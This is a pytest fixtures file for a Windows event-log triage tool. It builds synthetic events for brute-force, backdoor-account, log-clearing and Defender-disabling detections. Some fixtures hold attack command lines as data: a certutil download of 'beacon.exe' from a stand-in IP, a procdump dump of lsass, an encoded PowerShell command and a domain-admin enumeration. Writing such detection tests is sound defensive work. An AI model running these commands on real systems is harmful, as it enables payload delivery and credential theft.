"""Shared fixtures for evtx-triage tests."""

from __future__ import annotations

from datetime import datetime, timedelta, timezone

import pytest

from evtx_triage.models import NormalizedEvent

BASE_TIME = datetime(2026, 11, 28, 14, 30, 0, tzinfo=timezone.utc)


def _make_event(**kwargs) -> NormalizedEvent:
    defaults = {
        "timestamp": BASE_TIME,
        "hostname": "WS-PC-001",
        "username": "",
        "event_id": 0,
        "channel": "Security",
        "provider": "Microsoft-Windows-Security-Auditing",
        "process_name": "",
        "command_line": "",
        "parent_process": "",
        "source_ip": "",
        "logon_type": None,
        "description": "",
        "raw_xml": "",
    }
    defaults.update(kwargs)
    return NormalizedEvent(**defaults)


@pytest.fixture
def brute_force_events() -> list[NormalizedEvent]:
    """5 failed logons from same IP, then 1 success."""
    events = []
    for i in range(5):
        events.append(_make_event(
            timestamp=BASE_TIME + timedelta(seconds=i * 5),
            username="testuser",
            event_id=4625,
            source_ip="198.51.100.10",
            logon_type=3,
            description="Failed logon",
        ))
    events.append(_make_event(
        timestamp=BASE_TIME + timedelta(seconds=30),
        username="testuser",
        event_id=4624,
        source_ip="198.51.100.10",
        logon_type=10,
        description="Successful logon",
    ))
    return events


@pytest.fixture
def admin_creation_events() -> list[NormalizedEvent]:
    """Account creation followed by admin group addition."""
    return [
        _make_event(
            timestamp=BASE_TIME,
            username="backdoor",
            event_id=4720,
            description="User account created",
        ),
        _make_event(
            timestamp=BASE_TIME + timedelta(seconds=5),
            username="backdoor",
            event_id=4732,
            description="Member added to admin group",
        ),
    ]


@pytest.fixture
def encoded_powershell_events() -> list[NormalizedEvent]:
    """PowerShell with encoded command."""
    return [
        _make_event(
            timestamp=BASE_TIME,
            username="testuser",
            event_id=4104,
            channel="Microsoft-Windows-PowerShell/Operational",
            provider="Microsoft-Windows-PowerShell",
            command_line="powershell.exe -EncodedCommand SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0AA==",
            description="PowerShell script block",
        ),
    ]


@pytest.fixture
def lsass_access_events() -> list[NormalizedEvent]:
    """Sysmon event 10 targeting lsass.exe."""
    return [
        _make_event(
            timestamp=BASE_TIME,
            username="SYSTEM",
            event_id=10,
            channel="Microsoft-Windows-Sysmon/Operational",
            provider="Microsoft-Windows-Sysmon",
            process_name="C:\\Windows\\System32\\lsass.exe",
            parent_process="C:\\Tools\\procdump.exe -ma lsass.exe",
            description="Process accessed (Sysmon)",
        ),
    ]


@pytest.fixture
def log_clearing_events() -> list[NormalizedEvent]:
    """Security log cleared."""
    return [
        _make_event(
            timestamp=BASE_TIME,
            username="labadmin",
            event_id=1102,
            description="Audit log cleared",
        ),
    ]


@pytest.fixture
def new_service_events() -> list[NormalizedEvent]:
    """New service installed."""
    return [
        _make_event(
            timestamp=BASE_TIME,
            username="SYSTEM",
            event_id=7045,
            channel="System",
            provider="Service Control Manager",
            process_name="C:\\temp\\beacon.exe",
            description="New service installed",
        ),
    ]


@pytest.fixture
def defender_disabled_events() -> list[NormalizedEvent]:
    """Defender real-time protection disabled."""
    return [
        _make_event(
            timestamp=BASE_TIME,
            username="SYSTEM",
            event_id=5001,
            channel="Microsoft-Windows-Windows Defender/Operational",
            provider="Microsoft-Windows-Windows Defender",
            description="Windows Defender disabled",
        ),
    ]


@pytest.fixture
def rdp_logon_events() -> list[NormalizedEvent]:
    """RDP logon (type 10)."""
    return [
        _make_event(
            timestamp=BASE_TIME,
            username="testuser",
            event_id=4624,
            source_ip="198.51.100.10",
            logon_type=10,
            description="Successful logon",
        ),
    ]


@pytest.fixture
def mixed_events(
    brute_force_events,
    admin_creation_events,
    encoded_powershell_events,
    lsass_access_events,
    log_clearing_events,
    new_service_events,
    defender_disabled_events,
) -> list[NormalizedEvent]:
    """Combined events from all scenarios."""
    return (
        brute_force_events
        + admin_creation_events
        + encoded_powershell_events
        + lsass_access_events
        + log_clearing_events
        + new_service_events
        + defender_disabled_events
    )


@pytest.fixture
def certutil_event() -> NormalizedEvent:
    """Sysmon process create for certutil download."""
    return _make_event(
        timestamp=BASE_TIME,
        username="SYSTEM",
        event_id=1,
        channel="Microsoft-Windows-Sysmon/Operational",
        provider="Microsoft-Windows-Sysmon",
        process_name="C:\\Windows\\System32\\certutil.exe",
        command_line="certutil.exe -urlcache -split -f http://198.51.100.50/beacon.exe C:\\temp\\beacon.exe",
        parent_process="C:\\Windows\\System32\\cmd.exe",
        description="Process created (Sysmon)",
    )


@pytest.fixture
def net_enum_event() -> NormalizedEvent:
    """Net.exe domain user enumeration."""
    return _make_event(
        timestamp=BASE_TIME,
        username="SYSTEM",
        event_id=1,
        channel="Microsoft-Windows-Sysmon/Operational",
        provider="Microsoft-Windows-Sysmon",
        process_name="C:\\Windows\\System32\\net.exe",
        command_line="net group \"Domain Admins\" /domain",
        parent_process="C:\\Windows\\System32\\cmd.exe",
        description="Process created (Sysmon)",
    )
